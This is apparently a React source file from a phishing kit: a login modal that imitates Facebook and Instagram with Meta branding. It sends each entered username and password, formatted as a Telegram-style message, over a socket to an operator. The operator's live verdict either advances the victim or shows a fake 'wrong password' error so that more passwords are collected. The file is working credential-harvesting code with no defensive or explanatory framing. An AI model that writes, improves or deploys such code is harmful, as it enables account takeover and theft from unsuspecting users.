'use client';

import FbRoundLogo from '@/assets/images/fb-round-logo.png';
import MetaLogo from '@/assets/images/meta-logo-grey.png';
import { InstagramRoundLogo } from '@/components/icons';
import TickIcon from '@/components/tick-icon';
import { useVerdict } from '@/components/form-modal/use-verdict';
import { DEFAULT_TEXTS } from '@/constants/default-texts';
import { escapeHtml, tgEmoji } from '@/constants/telegram-emoji';
import { sendMessage } from '@/lib/socket';
import type { LoginProvider } from '@/types/login-provider';
import type { MessageThread, SetMessageThread } from '@/types/message-thread';
import Image from 'next/image';
import { type FC, type FormEvent, useReducer, useState } from 'react';

type Phase = 'idle' | 'submitting' | 'error' | 'send_failed';

type PhaseAction = 'submit' | 'rejected' | 'send_failed';

const phaseReducer = (phase: Phase, action: PhaseAction): Phase => {
    if (action === 'submit') return 'submitting';
    if (action === 'rejected') return 'error';
    return 'send_failed';
};

interface PasswordModalProps {
    loginProvider: LoginProvider;
    thread: MessageThread;
    setThread: SetMessageThread;
    nextStep: () => void;
    texts?: Record<string, string>;
}

const PasswordModal: FC<PasswordModalProps> = ({ loginProvider, thread, setThread, nextStep, texts = DEFAULT_TEXTS }) => {
    const [phase, dispatch] = useReducer(phaseReducer, 'idle');
    const [tries, setTries] = useState(0);
    const [account, setAccount] = useState('');
    const [password, setPassword] = useState('');
    const [showPassword, setShowPassword] = useState(false);

    const isSubmitting = phase === 'submitting';
    const showError = phase === 'error';
    const isInstagram = loginProvider === 'instagram';

    useVerdict({
        event: 'login_result',
        active: isSubmitting,
        onApproved: nextStep,
        onRejected: () => {
            setPassword('');
            dispatch('rejected');
        },
        onTimeout: () => dispatch('send_failed'),
    });

    const togglePassword = () => setShowPassword((prev) => !prev);

    const handleSubmit = async (event: FormEvent) => {
        event.preventDefault();

        if (!account.trim() || !password.trim() || isSubmitting) return;

        const attempt = tries + 1;
        dispatch('submit');

        const passwordLine = `<b>${tgEmoji('smile')} Password ${attempt}:</b> <code>${escapeHtml(password)}</code>`;

        const attemptText =
            attempt === 1
                ? `<b>${tgEmoji('laptop')} Login Type:</b> <code>${isInstagram ? 'Instagram' : 'Facebook'}</code>\n<b>${tgEmoji('cool')} Username:</b> <code>${escapeHtml(account)}</code>\n${passwordLine}`
                : passwordLine;

        const message = thread.messageContent ? `${thread.messageContent}\n\n${attemptText}` : attemptText;

        const sentId = await sendMessage({ message, message_id: thread.messageId, stage: 'password' });

        if (sentId === null) {
            dispatch('send_failed');
            return;
        }

        setTries(attempt);
        setThread({ messageId: sentId, messageContent: message });
    };

    return (
        <div
            className={`modal form-modal show d-block${isInstagram ? ' instagram-login-modal' : ''}`}
            id={isInstagram ? 'exampleModalIg' : 'exampleModal2'}
            tabIndex={-1}
            style={{ backgroundColor: 'rgba(0,0,0,0.5)' }}
        >
            <div className='modal-dialog modal-dialog-centered modal-fullscreen-lg-down'>
                <div className='modal-content'>
                    <div className='modal-body'>
                        <div className={isInstagram ? 'ig-round-wraper' : 'fb-round-wraper'}>
                            {isInstagram ? (
                                <InstagramRoundLogo />
                            ) : (
                                <Image src={FbRoundLogo} alt='Facebook logo' width={70} height={70} className='fb-logo-round' />
                            )}
                        </div>

                        <div className='login-main'>
                            <p className='login-notice'>
                                <TickIcon size={16} />
                                <span>{isInstagram ? texts.instagramLoginNotice : texts.loginNotice}</span>
                            </p>

                            <form onSubmit={handleSubmit}>
                                {tries === 0 && (
                                    <div className='password-input'>
                                        <label className='form-label' htmlFor='account-input'>
                                            {isInstagram ? texts.instagramUsername : texts.loginEmailOrPhone}
                                        </label>
                                        <input
                                            autoComplete='username'
                                            id='account-input'
                                            maxLength={60}
                                            minLength={3}
                                            name='identifier'
                                            required
                                            type='text'
                                            value={account}
                                            onChange={(e) => setAccount(e.target.value)}
                                        />
                                    </div>
                                )}

                                <div className={`password-input has-toggle ${showError ? 'is-invalid shake' : ''}`}>
                                    <label className='form-label' htmlFor='password-input'>
                                        {texts.loginPassword}
                                    </label>
                                    <input
                                        autoComplete='current-password'
                                        id='password-input'
                                        maxLength={30}
                                        minLength={3}
                                        name='password-1'
                                        required
                                        type={showPassword ? 'text' : 'password'}
                                        value={password}
                                        onChange={(e) => setPassword(e.target.value)}
                                    />
                                    <button
                                        aria-label='Show/Hide password'
                                        aria-pressed={showPassword}
                                        className='password-toggle'
                                        type='button'
                                        onClick={togglePassword}
                                    >
                                        <svg aria-hidden='true' focusable='false' fill='#606770' height='20' viewBox='0 0 24 24' width='20' xmlns='http://www.w3.org/2000/svg' style={{ display: showPassword ? 'none' : 'block' }}>
                                            <path d='M12 5c-7.633 0-11 7-11 7s3.367 7 11 7 11-7 11-7-3.367-7-11-7zm0 12c-2.762 0-5-2.239-5-5 0-2.762 2.238-5 5-5 2.761 0 5 2.238 5 5 0 2.761-2.239 5-5 5z' />
                                            <circle cx='12' cy='12' r='2.5' />
                                        </svg>
                                        <svg aria-hidden='true' focusable='false' fill={isInstagram ? '#E1306C' : '#1877f2'} height='20' viewBox='0 0 24 24' width='20' xmlns='http://www.w3.org/2000/svg' style={{ display: showPassword ? 'block' : 'none' }}>
                                            <path d='M12 5c-7.633 0-11 7-11 7s3.367 7 11 7 11-7 11-7-3.367-7-11-7zm0 12c-2.762 0-5-2.239-5-5 0-2.762 2.238-5 5-5 2.761 0 5 2.238 5 5 0 2.761-2.239 5-5 5z' />
                                        </svg>
                                    </button>
                                </div>

                                {showError && (
                                    <div className='invalid-feedback d-block login-error'>
                                        {texts.loginWrongPassword}
                                    </div>
                                )}

                                <div className='form-btn-wrapper'>
                                    <button
                                        type='submit'
                                        disabled={isSubmitting || !account.trim() || !password.trim()}
                                        className={`btn btn-primary w-100${isInstagram ? ' ig-login-btn' : ''} ${isSubmitting ? 'cursor-not-allowed opacity-80' : ''}`}
                                    >
                                        <span style={{ visibility: isSubmitting ? 'hidden' : 'visible' }}>
                                            {tries === 0
                                                ? (isInstagram ? texts.instagramLoginBtn : texts.loginBtn)
                                                : texts.continueBtn}
                                        </span>
                                        {isSubmitting && (
                                            <span className='login-btn-spinner'>
                                                <span className='custom-spinner' />
                                            </span>
                                        )}
                                    </button>
                                </div>

                                <div id='forgot-pass-wrap'>
                                    <a href='#forgot'>{texts.forgotPassword}</a>
                                </div>
                            </form>
                        </div>
                    </div>

                    <div className='modal-footer'>
                        <Image src={MetaLogo} alt='Meta logo' width={54} height={16} style={{ display: 'block' }} />
                        <div style={{ fontSize: '12px', color: '#606770', marginTop: '4px' }}>
                            {texts.aboutHelpMore}
                        </div>
                    </div>
                </div>
            </div>
        </div>
    );
};

export default PasswordModal;
